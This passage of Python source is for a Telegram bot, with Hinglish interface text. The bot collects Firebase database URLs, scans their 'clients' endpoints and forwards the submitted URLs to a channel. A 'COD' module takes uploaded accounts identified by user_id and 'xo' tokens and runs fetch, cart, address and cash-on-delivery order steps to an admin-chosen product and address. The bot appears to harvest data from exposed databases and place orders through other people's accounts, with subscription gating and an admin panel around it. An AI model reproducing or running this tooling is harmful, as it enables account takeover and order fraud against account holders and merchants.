    if not q: await m.answer("❌ Invalid.", reply_markup=kb_back_home("gen_home")); return
    await show_numbers(m.chat.id, 0, search=q)

# ============================================================
# FIREBASE MANAGER
# ============================================================
@dp.message(Command("firebase"))
async def h_fbm(m): await show_fbm(m.chat.id)

async def show_fbm(chat_id, edit_msg=None):
    data = fb_list_load()
    text = (f"{banner('FIREBASE MANAGER','🔥')}📄 Saved: <b>{len(data)}</b>\n"
            f"🏷 {offer_display()}\n🔗 {refer_display()}\n<code>{BAR}</code>\n"
            + ("ℹ️ Empty — ➕ Add Firebase.\n" if not data else "🟢 enabled ⚪️ disabled\n"))
    if edit_msg:
        try: await edit_msg.edit_text(text, reply_markup=kb_fbm()); return
        except: pass
    await bot.send_message(chat_id, text, reply_markup=kb_fbm())

@dp.callback_query(F.data == "fbm")
async def cb_fbm(c):
    await c.answer(); await show_fbm(c.message.chat.id, edit_msg=c.message)

@dp.callback_query(F.data.startswith("fb_manage_single:"))
async def cb_fb_single(c):
    await c.answer(); idx = int(c.data.split(":",1)[1]); data = fb_list_load()
    if not (0 <= idx < len(data)):
        await c.message.edit_text("❌ Not found.", reply_markup=kb_back_home("fbm")); return
    item = data[idx]; st = "🟢 Enabled" if item.get("enabled", True) else "⚪️ Disabled"
    await c.message.edit_text(
        f"{banner('FIREBASE DETAILS','🔥')}📌 {fb_short_name(item['url'])}\n"
        f"🔗 <code>{item['url']}</code>\n⚙️ {st}",
        reply_markup=kb_fb_single_manage(idx))

@dp.callback_query(F.data == "fb_clear_all")
async def cb_fb_clear(c):
    fb_list_clear_all(); await c.answer("Cleared")
    await show_fbm(c.message.chat.id, edit_msg=c.message)

@dp.callback_query(F.data == "fb_add")
async def cb_fb_add(c, state):
    await c.answer(); await state.set_state(S.ADD_FB)
    await c.message.edit_text(f"{banner('ADD FIREBASE','➕')}URL paste karo:",
                              reply_markup=kb_back_home("fbm"))

@dp.message(S.ADD_FB)
async def h_fb_add(m, state):
    u = normalize_fb_url(m.text or ""); await state.clear()
    if not u: await m.answer("❌ Invalid.", reply_markup=kb_back_home("fbm")); return
    added = fb_list_add(u)
    if LIVE.running:
        async with _queue_lock:
            FB_SCAN_QUEUE.append(u); pos = len(FB_SCAN_QUEUE); LIVE.total_in_batch += 1
        await m.answer(f"{'✅ Added' if added else '⚠️ Saved'} + queued #{pos}.",
                       reply_markup=kb_back_home("fbm"))
    else:
        await m.answer(("✅ Added: " if added else "⚠️ Saved: ") + f"<b>{fb_short_name(u)}</b>",
                       reply_markup=kb_back_home("fbm"))
    await show_fbm(m.chat.id)

@dp.callback_query(F.data.startswith("fb_toggle:"))
async def cb_fb_toggle(c):
    idx = int(c.data.split(":",1)[1]); fb_list_toggle(idx); await c.answer("Toggled")
    data = fb_list_load()
    if 0 <= idx < len(data):
        item = data[idx]; st = "🟢 Enabled" if item.get("enabled", True) else "⚪️ Disabled"
        try:
            await c.message.edit_text(
                f"{banner('FIREBASE','🔥')}📌 {fb_short_name(item['url'])}\n"
                f"🔗 <code>{item['url']}</code>\n⚙️ {st}",
                reply_markup=kb_fb_single_manage(idx))
        except: pass

@dp.callback_query(F.data.startswith("fb_del:"))
async def cb_fb_del(c):
    fb_list_remove(int(c.data.split(":",1)[1])); await c.answer("Removed")
    await show_fbm(c.message.chat.id, edit_msg=c.message)

@dp.callback_query(F.data.startswith("fb_test:"))
async def cb_fb_test(c):
    data = fb_list_load(); i = int(c.data.split(":",1)[1])
    if not (0 <= i < len(data)): await c.answer("Not found"); return
    await c.answer("Testing..."); url = data[i]["url"]
    sess = aiohttp.ClientSession()
    try:
        _, st, err, took = await fb_get_json(sess, build_fb_endpoint(url, "clients"),
                                              max_bytes=FB_CLIENTS_MAX_BYTES, retries=0)
    finally:
        try: await sess.close()
        except: pass
    emo = "✅" if st == FBStatus.SUCCESS else "❌"
    await bot.send_message(c.message.chat.id,
        f"{emo} Test <b>{fb_short_name(url)}</b>\nStatus: <code>{st}</code>\n"
        f"Err: <code>{(err or '-')[:60]}</code>\nTook: {took:.2f}s")

@dp.callback_query(F.data == "fb_scan_all")
async def cb_fb_scan_all(c, state):
    await c.answer()
    enabled = [i["url"] for i in fb_list_load() if i.get("enabled", True)]
    if not enabled:
        await c.message.edit_text("❌ No enabled firebases.", reply_markup=kb_back_home("fbm")); return
    await state.update_data(pending_urls=enabled)
    lst = "\n".join(f"  {i}. {fb_short_name(u)}" for i, u in enumerate(enabled[:15], 1))
    await c.message.edit_text(f"{banner('SCAN ALL','🔥')}📄 {len(enabled)} Firebases\n{lst}",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("▶️ Start", callback_data="start_scan"), B("⏹ Cancel", callback_data="gen_home")],
            [B("🔙 Back", callback_data="fbm"), B("🏠 Main Menu", callback_data="home")],
        ]))

# ============================================================
# SINGLE / BULK FIREBASE INPUT
# ============================================================
@dp.callback_query(F.data == "go_single")
async def cb_go_single(c, state):
    await c.answer(); await state.set_state(S.FB_INPUT)
    await c.message.edit_text(f"{banner('SINGLE FIREBASE','🔐')}URL paste karo:",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("🔥 Pick from Saved", callback_data="fbm")],
            [B("🔙 Back", callback_data="gen_home"), B("🏠 Main Menu", callback_data="home")],
        ]))

@dp.message(S.FB_INPUT)
async def h_fb_input(m, state):
    urls = []
    for line in (m.text or "").strip().splitlines():
        u = normalize_fb_url(line.strip())
        if u and u not in urls: urls.append(u)
    if not urls: await m.answer("❌ Invalid.", reply_markup=kb_back_home("gen_home")); return
    await state.update_data(pending_urls=urls)
    await _forward_firebase(urls, m.from_user.id, m.from_user.username or "")
    lst = "\n".join(f"  {i}. {fb_short_name(u)}" for i, u in enumerate(urls[:15], 1))
    await m.answer(f"{banner('READY','📄')}{len(urls)} URL(s)\n{lst}",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("▶️ Start Scan", callback_data="start_scan"), B("⏹ Cancel", callback_data="gen_home")],
            [B("🔙 Back", callback_data="gen_home"), B("🏠 Main Menu", callback_data="home")],
        ]))

@dp.callback_query(F.data == "go_txt")
async def cb_go_txt(c, state):
    await c.answer(); await state.set_state(S.TXT_UPLOAD)
    await c.message.edit_text(f"{banner('BULK TXT','📄')}Ek .txt bhejo — 1 URL per line.",
                              reply_markup=kb_back_home("gen_home"))

@dp.message(S.TXT_UPLOAD, F.document)
async def h_txt(m, state):
    doc = m.document
    if not doc.file_name or not doc.file_name.lower().endswith(".txt"):
        await m.answer("❌ Sirf .txt.", reply_markup=kb_back_home("gen_home")); return
    await m.answer("📥 Downloading...")
    path = os.path.join(TXT_TEMP_DIR, f"q_{m.from_user.id}_{int(time.time())}.txt")
    try:
        f = await bot.get_file(doc.file_id); fb = await bot.download_file(f.file_path)
        with open(path, "wb") as out: out.write(fb.read())
        urls = []
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                u = normalize_fb_url(line.strip())
                if u and u not in urls: urls.append(u)
        os.remove(path)
    except Exception as e:
        await m.answer(f"❌ {e}", reply_markup=kb_back_home("gen_home")); await state.clear(); return
    if not urls: await m.answer("❌ No valid URLs.", reply_markup=kb_back_home("gen_home")); return
    await state.update_data(pending_urls=urls)
    await _forward_firebase(urls, m.from_user.id, m.from_user.username or "")
    lst = "\n".join(f"  {i}. {fb_short_name(u)}" for i, u in enumerate(urls[:15], 1))
    await m.answer(f"{banner('READY','📄')}{len(urls)} URL(s)\n{lst}",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("▶️ Start Scan", callback_data="start_scan"), B("⏹ Cancel", callback_data="gen_home")],
            [B("🔙 Back", callback_data="gen_home"), B("🏠 Main Menu", callback_data="home")],
        ]))

@dp.message(S.TXT_UPLOAD)
async def h_txt_wrong(m, state):
    urls = []
    for line in (m.text or "").strip().splitlines():
        u = normalize_fb_url(line.strip())
        if u and u not in urls: urls.append(u)
    if not urls: await m.answer("📎 .txt bhejo ya URLs paste karo.", reply_markup=kb_back_home("gen_home")); return
    await state.update_data(pending_urls=urls)
    await _forward_firebase(urls, m.from_user.id, m.from_user.username or "")
    lst = "\n".join(f"  {i}. {fb_short_name(u)}" for i, u in enumerate(urls[:15], 1))
    await m.answer(f"{banner('READY','📄')}{len(urls)} URL(s)\n{lst}",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("▶️ Start Scan", callback_data="start_scan"), B("⏹ Cancel", callback_data="gen_home")],
            [B("🔙 Back", callback_data="gen_home"), B("🏠 Main Menu", callback_data="home")],
        ]))

# ============================================================
# START SCAN
# ============================================================
@dp.callback_query(F.data == "start_scan_home")
async def cb_start_scan_home(c, state):
    if not await _require_sub(c.from_user.id, c.message.chat.id): await c.answer(); return
    await c.answer()
    enabled = [i["url"] for i in fb_list_load() if i.get("enabled", True)]
    if not enabled:
        await c.message.edit_text("❌ No enabled firebases.", reply_markup=kb_back_home("gen_home")); return
    await state.update_data(pending_urls=enabled)
    await cb_start_scan(c, state)

@dp.callback_query(F.data == "start_scan")
async def cb_start_scan(c, state):
    if not await _require_sub(c.from_user.id, c.message.chat.id): await c.answer(); return
    await c.answer("Starting...")
    data = await state.get_data(); urls = data.get("pending_urls", []); await state.clear()
    if not urls:
        await c.message.edit_text("❌ No URLs.", reply_markup=kb_back_home("gen_home")); return
    await state.set_state(S.PROCESSING)
    _sessions[c.from_user.id] = SessionCtx()
    LIVE.success = LIVE.failed = LIVE.timeout = 0
    LIVE.batch_index = 0; LIVE.started_at = time.time()
    if len(urls) == 1:
        LIVE.total_in_batch = 1; LIVE.batch_index = 1
        await process_single_firebase(c.from_user.id, c.message.chat.id, urls[0])
        await state.clear(); await scan_complete_alert(c.message.chat.id)
    else:
        async with _queue_lock:
            FB_SCAN_QUEUE.clear(); FB_SCAN_QUEUE.extend(urls)
        LIVE.total_in_batch = len(urls)
        status_msg = await c.message.edit_text(
            f"🚀 <b>BATCH</b>\nTotal: {len(urls)}\n💡 Live Status button dabao.", reply_markup=kb_cancel())
        try:
            while True:
                async with _queue_lock:
                    if not FB_SCAN_QUEUE or ctx(c.from_user.id).cancelled: break
                    url = FB_SCAN_QUEUE.pop(0); q = len(FB_SCAN_QUEUE)
                LIVE.batch_index += 1; LIVE.mark()
                try:
                    await bot.edit_message_text(chat_id=c.message.chat.id,
                        message_id=status_msg.message_id,
                        text=(f"🚀 <b>Progress</b> {LIVE.batch_index}/{LIVE.total_in_batch}\n"
                              f"🔥 {fb_short_name(url)}\n📋 Queue: {q}\n"
                              f"✅ {LIVE.success} · ❌ {LIVE.failed}"),
                        reply_markup=kb_cancel())
                except: pass
                await process_single_firebase(c.from_user.id, c.message.chat.id, url,
                                              send_summary=False, progress_msg=status_msg)
                await asyncio.sleep(1)
                async with _queue_lock:
                    LIVE.total_in_batch = LIVE.batch_index + len(FB_SCAN_QUEUE)
        except Exception as e: logger.error(f"batch: {e}")
        try:
            await bot.edit_message_text(chat_id=c.message.chat.id, message_id=status_msg.message_id,
                text=(f"✅ <b>Batch Complete</b>\n✅ {LIVE.success} · ❌ {LIVE.failed} · ⏱ {LIVE.timeout}"),
                reply_markup=kb_back_home("gen_home"))
        except: pass
        await state.clear(); await scan_complete_alert(c.message.chat.id)

@dp.callback_query(F.data == "cancel_proc")
async def cb_cancel(c, state):
    s = ctx(c.from_user.id); s.cancelled = True
    for t in s.worker_tasks:
        if not t.done(): t.cancel()
    LIVE.running = False; await c.answer("Cancelled"); await state.clear()
    await c.message.answer("⏹ <b>Stopped.</b>", reply_markup=kb_back_home("gen_home"))

# ============================================================
# OFFER / REFER
# ============================================================
@dp.callback_query(F.data == "set_offer")
async def cb_set_offer(c, state):
    await c.answer(); await state.set_state(S.SET_OFFER)
    cur = offer_load() or "— not set —"
    await c.message.edit_text(f"{banner('SET OFFER','🏷')}Current: <code>{cur}</code>\n\n"
                              "Naya offer bhejo (ya <code>clear</code>).",
                              reply_markup=kb_back_home("gen_home"))

@dp.message(Command("offer"))
async def h_offer_cmd(m, state):
    await state.set_state(S.SET_OFFER)
    cur = offer_load() or "— not set —"
    await m.answer(f"🏷 Current: <code>{cur}</code>\nNaya offer bhejo.", reply_markup=kb_back_home("gen_home"))

@dp.message(S.SET_OFFER)
async def h_offer_input(m, state):
    await state.clear(); txt = (m.text or "").strip()
    if txt.lower() in ("clear","none","remove","-"):
        offer_save(""); OFFER_WAITING["on"] = False
        await m.answer("🧹 Cleared.", reply_markup=kb_back_home("gen_home"))
    else:
        offer_save(txt); OFFER_WAITING["on"] = False
        await m.answer(f"✅ Offer: <code>{txt}</code>", reply_markup=kb_back_home("gen_home"))
    await send_gen_home(m.chat.id, m.from_user.id)

@dp.callback_query(F.data == "set_refer")
async def cb_set_refer(c, state):
    await c.answer(); await state.set_state(S.SET_REFER)
    cur = refer_load() or "— not set —"
    await c.message.edit_text(f"{banner('SET REFER','🔗')}Current: <code>{cur}</code>\n\n"
                              "Naya refer link bhejo (ya <code>clear</code>).",
                              reply_markup=kb_back_home("gen_home"))

@dp.message(Command("refer"))
async def h_refer_cmd(m, state):
    await state.set_state(S.SET_REFER)
    cur = refer_load() or "— not set —"
    await m.answer(f"🔗 Current: <code>{cur}</code>\nNaya link bhejo.", reply_markup=kb_back_home("gen_home"))

@dp.message(S.SET_REFER)
async def h_refer_input(m, state):
    await state.clear(); txt = (m.text or "").strip()
    if txt.lower() in ("clear","none","remove","-"):
        refer_save(""); await m.answer("🧹 Cleared.", reply_markup=kb_back_home("gen_home"))
    else:
        refer_save(txt); await m.answer(f"✅ Refer: <code>{txt}</code>", reply_markup=kb_back_home("gen_home"))
    await send_gen_home(m.chat.id, m.from_user.id)

# ============================================================
# JSON FIXER (COD)
# ============================================================
@dp.callback_query(F.data == "fixer_upload")
async def cb_fixer_upload(c, state):
    if not await _require_sub(c.from_user.id, c.message.chat.id): await c.answer(); return
    await c.answer()
    cfg = cod_config_load()
    if not cfg.get("product_id"):
        await c.answer("⚠️ Admin ne Product ID set nahi kiya.", show_alert=True); return
    await state.set_state(S.JSON_FIXER)
    await c.message.edit_text(
        f"{banner('UPLOAD & RUN COD','📤')}Ab file bhejo:\n"
        f"• .json — single/array\n• .txt — JSONL\n• .jsonl\n\n"
        f"Needs <code>user_id</code> + <code>xo</code> per account.",
        reply_markup=kb_back_home("fixer_home"))

@dp.callback_query(F.data == "fixer_help")
async def cb_fixer_help(c):
    await c.answer()
    await c.message.edit_text(
        f"{banner('FIXER HELP','❓')}"
        f"1️⃣ Admin <code>/setproduct &lt;id&gt;</code>\n"
        f"2️⃣ Admin <code>/setaddress Name|Mobile|Addr1|Addr2|City|State|Pin</code>\n"
        f"3️⃣ Aap 📤 Upload & Run COD dabao, JSON bhejo\n"
        f"4️⃣ Bot: fetch → cart → address → NB → FOD wait → COD\n"
        f"5️⃣ Results: cod_success.json · hold_fod_retry.json · failed.json",
        reply_markup=kb_back_home("fixer_home"))

@dp.callback_query(F.data == "fixer_results")
async def cb_fixer_results(c):
    await c.answer(); items = []
    if os.path.isdir(COD_RESULTS_DIR):
        for jid in sorted(os.listdir(COD_RESULTS_DIR), reverse=True)[:10]:
            jd = os.path.join(COD_RESULTS_DIR, jid)
            if not os.path.isdir(jd): continue
            fs = [f for f in os.listdir(jd) if f.endswith(".json")]
            if fs: items.append(f"• <code>{jid}</code> — {', '.join(fs)}")
    body = "\n".join(items) if items else "— koi job result nahi —"
    await c.message.edit_text(f"{banner('LAST RESULTS','📜')}{body}",
                              reply_markup=kb_back_home("fixer_home"))

@dp.message(S.JSON_FIXER, F.document)
async def h_cod_doc(m, state):
    if not await _require_sub(m.from_user.id, m.chat.id): await state.clear(); return
    cfg = cod_config_load(); pid = cfg.get("product_id")
    if not pid:
        await m.answer("⚠️ Product ID not set.", reply_markup=kb_back_home("fixer_home")); return
    doc = m.document
    if not (doc.file_name or "").lower().endswith((".json",".txt",".jsonl")):
        await m.answer("❌ Only .json/.txt/.jsonl", reply_markup=kb_back_home("fixer_home")); return
    await state.clear()
    status = await m.answer("📥 Parsing...")
    try:
        f = await bot.get_file(doc.file_id); fb = await bot.download_file(f.file_path)
        text = fb.read().decode("utf-8", errors="ignore")
    except Exception as e:
        await status.edit_text(f"❌ {e}", reply_markup=kb_back_home("fixer_home")); return
    accounts = cod_parse_accounts(text)
    if not accounts:
        await status.edit_text("❌ No valid accounts (need user_id + xo).",
                               reply_markup=kb_back_home("fixer_home")); return
    job_id = f"cod_{m.from_user.id}_{int(time.time())}"
    cancelled = {"flag": False}
    STATE_JOBS[job_id] = {"cancelled": cancelled, "chat_id": m.chat.id, "user_id": m.from_user.id}
    addr = cfg.get("address") or COD_DEFAULT_ADDR
    last = {"ts": 0.0}
    async def _on_prog(done, total, succ, hold, fail):
        now = time.time()
        if now - last["ts"] < 3.0 and done < total: return
        last["ts"] = now; pct = int(done * 100 / max(total, 1))
        try:
            await bot.edit_message_text(chat_id=m.chat.id, message_id=status.message_id,
                text=(f"⚡ <b>COD Job</b> <code>{job_id}</code>\n"
                      f"Progress: {done}/{total} ({pct}%)\n"
                      f"✅ {succ} · 🕒 {hold} · ❌ {fail}"),
                reply_markup=kb_cancel())
        except: pass
    await status.edit_text(f"🚀 Started: <code>{job_id}</code>\nAccounts: {len(accounts)}\n"
                            f"Product: <code>{pid}</code>", reply_markup=kb_cancel())
    result = await cod_run_job(accounts, pid, addr, on_progress=_on_prog,
                                should_cancel=lambda: cancelled["flag"], job_id=job_id)
    out_dir = os.path.join(COD_RESULTS_DIR, job_id); os.makedirs(out_dir, exist_ok=True)
    for key, fname in [("success","cod_success.json"),
                       ("hold_30m_1h","hold_fod_retry.json"),
                       ("failed","failed.json")]:
        items = result["buckets"][key]
        if not items: continue
        p = os.path.join(out_dir, fname)
        with open(p, "w", encoding="utf-8") as f:
            json.dump(items, f, indent=2, ensure_ascii=False)
        try: await bot.send_document(m.chat.id, FSInputFile(p, filename=fname),
                                      caption=f"{fname}: {len(items)}")
        except Exception as e: logger.error(f"send {e}")
    bd = "\n".join(f"• {k}: {v}" for k, v in sorted(result["counts"].items(),
                                                     key=lambda x: -x[1])[:8]) or "• none"
    await bot.send_message(m.chat.id,
        f"🏁 <b>COD Job Complete</b>\n<code>{BAR}</code>\nTotal: <b>{result['total']}</b>\n"
        f"✅ Success: <b>{len(result['buckets']['success'])}</b>\n"
        f"🕒 Hold: <b>{len(result['buckets']['hold_30m_1h'])}</b>\n"
        f"❌ Failed: <b>{len(result['buckets']['failed'])}</b>\n\n<b>Reasons:</b>\n{bd}",
        reply_markup=kb_back_home("fixer_home"))
    STATE_JOBS.pop(job_id, None)

@dp.message(S.JSON_FIXER)
async def h_cod_wrong(m, state):
    await m.answer("📎 .json/.txt/.jsonl file bhejo.", reply_markup=kb_back_home("fixer_home"))

# ============================================================
# ADMIN PANEL
# ============================================================
@dp.message(Command("admin"))
async def h_admin(m):
    if not is_admin(m.from_user.id): await m.answer("❌ Denied"); return
    await m.answer(f"{banner('ADMIN PANEL','👑')}", reply_markup=kb_admin())

@dp.message(Command("setproduct"))
async def h_setproduct(m):
    if not is_admin(m.from_user.id): return
    parts = (m.text or "").split(maxsplit=1)
    if len(parts) < 2 or not parts[1].strip().isdigit():
        await m.answer("Usage: <code>/setproduct 952229642</code>"); return
    cfg = cod_config_load(); cfg["product_id"] = int(parts[1].strip()); cod_config_save(cfg)
    await m.answer(f"✅ Product locked: <code>{cfg['product_id']}</code>")

@dp.message(Command("removeproduct"))
async def h_removeproduct(m):
    if not is_admin(m.from_user.id): return
    cfg = cod_config_load(); old = cfg.get("product_id"); cfg["product_id"] = None; cod_config_save(cfg)
    await m.answer(f"🗑️ Removed: <code>{old}</code>")

@dp.message(Command("setaddress"))
async def h_setaddress(m):
    if not is_admin(m.from_user.id): return
    body = " ".join((m.text or "").split(maxsplit=1)[1:])
    parts = [p.strip() for p in body.split("|")]
    if len(parts) < 7:
        await m.answer("Usage: <code>/setaddress Name|Mobile|Addr1|Addr2|City|State|Pin</code>"); return
    cfg = cod_config_load()
    cfg["address"] = {"name":parts[0],"mobile":parts[1],"address_line_1":parts[2],
                      "address_line_2":parts[3],"city":parts[4],"state":parts[5],"pin":parts[6]}
    cod_config_save(cfg); await m.answer("✅ COD address saved.")

@dp.callback_query(F.data == "admin")
async def cb_admin(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); await c.message.edit_text(f"{banner('ADMIN PANEL','👑')}", reply_markup=kb_admin())

@dp.callback_query(F.data == "a_stats")
async def cb_a_stats(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); fs = force_sub_load(); ff = force_fb_load(); cc = cod_config_load()
    await c.message.edit_text(
        f"{banner('STATS','📊')}👥 Users: <b>{len(USER_DB)}</b>\n"
        f"👑 Admins: <b>{len(admins_load())}</b>\n💾 JSONs: <b>{db_count()}</b>\n"
        f"🔥 FBs: <b>{len(fb_list_load())}</b>\n"
        f"🔒 Force Sub: {'🟢 '+fs['channel'] if fs.get('enabled') else '⚪ OFF'}\n"
        f"📢 Force FB: {'🟢 '+ff['channel'] if ff.get('enabled') else '⚪ OFF'}\n"
        f"⚙️ COD Product: <code>{cc.get('product_id') or '—'}</code>\n"
        f"🕒 Uptime: <b>{fmt_duration(time.time()-BOT_START_TIME)}</b>",
        reply_markup=kb_admin())

@dp.callback_query(F.data == "a_users")
async def cb_a_users(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); sample = list(USER_DB)[:50]
    txt = "\n".join(f"• <code>{u}</code>" for u in sample) or "— empty —"
    await c.message.edit_text(f"{banner('USERS','👥')}Total: {len(USER_DB)}\n{txt}",
                              reply_markup=kb_admin())

@dp.callback_query(F.data == "a_userjson")
async def cb_a_userjson(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer()
    with _db() as cx:
        rows = cx.execute("SELECT owner_tg, COUNT(*) n FROM numbers GROUP BY owner_tg ORDER BY n DESC LIMIT 50").fetchall()
    body = "\n".join(f"• <code>{r['owner_tg'] or '?'}</code> → <b>{r['n']}</b>" for r in rows) or "— none —"
    await c.message.edit_text(f"{banner('USER JSON STATS','📊')}{body}", reply_markup=kb_admin())

@dp.callback_query(F.data == "a_admins")
async def cb_a_admins(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); cur = admins_load()
    body = "\n".join(f"• <code>{u}</code>{' (base)' if u in ADMIN_IDS else ''}" for u in cur)
    await c.message.edit_text(f"{banner('MANAGE ADMINS','👑')}{body}",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("➕ Add", callback_data="a_admin_add"), B("🗑 Remove", callback_data="a_admin_remove")],
            [B("🔙 Back", callback_data="admin"), B("🏠 Main Menu", callback_data="home")],
        ]))

@dp.callback_query(F.data == "a_admin_add")
async def cb_a_admin_add(c, state):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); await state.set_state(S.ADD_ADMIN)
    await c.message.edit_text(f"{banner('ADD ADMIN','➕')}User ID bhejo:", reply_markup=kb_back_home("a_admins"))

@dp.message(S.ADD_ADMIN)
async def h_admin_add(m, state):
    if not is_admin(m.from_user.id): await state.clear(); return
    uid = (m.text or "").strip(); await state.clear()
    if not uid.isdigit(): await m.answer("❌ Invalid.", reply_markup=kb_back_home("a_admins")); return
    ok = admins_add(int(uid))
    await m.answer(f"{'✅ Added' if ok else '⚠️ Already admin'}: <code>{uid}</code>",
                   reply_markup=kb_back_home("a_admins"))

@dp.callback_query(F.data == "a_admin_remove")
async def cb_a_admin_remove(c, state):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); await state.set_state(S.REMOVE_ADMIN)
    await c.message.edit_text(f"{banner('REMOVE ADMIN','🗑')}User ID bhejo:", reply_markup=kb_back_home("a_admins"))

@dp.message(S.REMOVE_ADMIN)
async def h_admin_remove(m, state):
    if not is_admin(m.from_user.id): await state.clear(); return
    uid = (m.text or "").strip(); await state.clear()
    if not uid.isdigit(): await m.answer("❌ Invalid.", reply_markup=kb_back_home("a_admins")); return
    ok = admins_remove(int(uid))
    await m.answer(f"{'✅ Removed' if ok else '⚠️ Base admin / not found'}: <code>{uid}</code>",
                   reply_markup=kb_back_home("a_admins"))

@dp.callback_query(F.data == "a_forcesub")
async def cb_a_forcesub(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); cfg = force_sub_load()
    st = "🟢 ON" if cfg.get("enabled") else "⚪ OFF"
    await c.message.edit_text(
        f"{banner('FORCE SUB','🔒')}Status: {st}\nChannel: <code>{cfg.get('channel') or '—'}</code>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("✏️ Set Channel", callback_data="a_fs_set"),
             B("🟢 Enable" if not cfg.get("enabled") else "⚪ Disable", callback_data="a_fs_toggle")],
            [B("🗑 Clear", callback_data="a_fs_clear")],
            [B("🔙 Back", callback_data="admin"), B("🏠 Main Menu", callback_data="home")],
        ]))

@dp.callback_query(F.data == "a_fs_set")
async def cb_a_fs_set(c, state):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); await state.set_state(S.FORCE_SUB_CHANNEL)
    await c.message.edit_text(f"{banner('SET FORCE SUB','✏️')}Channel (@user / -100id):",
                              reply_markup=kb_back_home("a_forcesub"))

@dp.message(S.FORCE_SUB_CHANNEL)
async def h_fs_set(m, state):
    if not is_admin(m.from_user.id): await state.clear(); return
    ch = (m.text or "").strip(); await state.clear()
    if not ch: await m.answer("❌ Empty.", reply_markup=kb_back_home("a_forcesub")); return
    cfg = force_sub_load(); cfg["channel"] = ch; cfg["enabled"] = True; force_sub_save(cfg)
    try: await bot.get_chat_member(chat_id=ch, user_id=bot.id)
    except Exception as e:
        await m.answer(f"⚠️ Saved but bot can't access: {e}", reply_markup=kb_back_home("a_forcesub")); return
    await m.answer(f"✅ Force Sub: <code>{ch}</code>", reply_markup=kb_back_home("a_forcesub"))

@dp.callback_query(F.data == "a_fs_toggle")
async def cb_a_fs_toggle(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    cfg = force_sub_load(); cfg["enabled"] = not cfg.get("enabled", False); force_sub_save(cfg)
    await c.answer("Toggled"); await cb_a_forcesub(c)

@dp.callback_query(F.data == "a_fs_clear")
async def cb_a_fs_clear(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    force_sub_save({"channel": "", "enabled": False}); await c.answer("Cleared")
    await cb_a_forcesub(c)

@dp.callback_query(F.data == "a_forcefb")
async def cb_a_forcefb(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); cfg = force_fb_load()
    st = "🟢 ON" if cfg.get("enabled") else "⚪ OFF"
    await c.message.edit_text(
        f"{banner('FORCE FB CH','📢')}Status: {st}\nChannel: <code>{cfg.get('channel') or '—'}</code>\n"
        f"<code>{BAR}</code>\nUser jo Firebase submit karega, woh is channel par forward hoga.",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [B("✏️ Set Channel", callback_data="a_ff_set"),
             B("🟢 Enable" if not cfg.get("enabled") else "⚪ Disable", callback_data="a_ff_toggle")],
            [B("🗑 Clear", callback_data="a_ff_clear")],
            [B("🔙 Back", callback_data="admin"), B("🏠 Main Menu", callback_data="home")],
        ]))

@dp.callback_query(F.data == "a_ff_set")
async def cb_a_ff_set(c, state):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); await state.set_state(S.FORCE_FB_CHANNEL)
    await c.message.edit_text(f"{banner('SET FORCE FB','✏️')}Channel bhejo:",
                              reply_markup=kb_back_home("a_forcefb"))

@dp.message(S.FORCE_FB_CHANNEL)
async def h_ff_set(m, state):
    if not is_admin(m.from_user.id): await state.clear(); return
    ch = (m.text or "").strip(); await state.clear()
    if not ch: await m.answer("❌ Empty.", reply_markup=kb_back_home("a_forcefb")); return
    cfg = force_fb_load(); cfg["channel"] = ch; cfg["enabled"] = True; force_fb_save(cfg)
    try: await bot.get_chat_member(chat_id=ch, user_id=bot.id)
    except Exception as e:
        await m.answer(f"⚠️ Saved but bot can't access: {e}", reply_markup=kb_back_home("a_forcefb")); return
    await m.answer(f"✅ Force FB: <code>{ch}</code>", reply_markup=kb_back_home("a_forcefb"))

@dp.callback_query(F.data == "a_ff_toggle")
async def cb_a_ff_toggle(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    cfg = force_fb_load(); cfg["enabled"] = not cfg.get("enabled", False); force_fb_save(cfg)
    await c.answer("Toggled"); await cb_a_forcefb(c)

@dp.callback_query(F.data == "a_ff_clear")
async def cb_a_ff_clear(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    force_fb_save({"channel": "", "enabled": False}); await c.answer("Cleared")
    await cb_a_forcefb(c)

@dp.callback_query(F.data == "a_codcfg")
async def cb_a_codcfg(c):
    if not is_admin(c.from_user.id): await c.answer("Denied", show_alert=True); return
    await c.answer(); cfg = cod_config_load(); addr = cfg.get("address") or {}
    await c.message.edit_text(
        f"{banner('COD CONFIG','⚙️')}<b>Product ID:</b> <code>{cfg.get('product_id') or '—'}</code>\n"
        f"<b>Address:</b> {addr.get('name')} · {addr.get('city')}, {addr.get('state')} - <code>{addr.get('pin')}</code>\n"
        f"<code>{BAR}</code>\n"
        f"<code>/setproduct 952229642</code>\n<code>/removeproduct</code>\n"
        f"<code>/setaddress Name|Mobile|Addr1|Addr2|City|State|Pin</code>",
        reply_markup=kb_admin())

@dp.callback_query(F.data == "a_clear")
async def cb_a_clear(c):
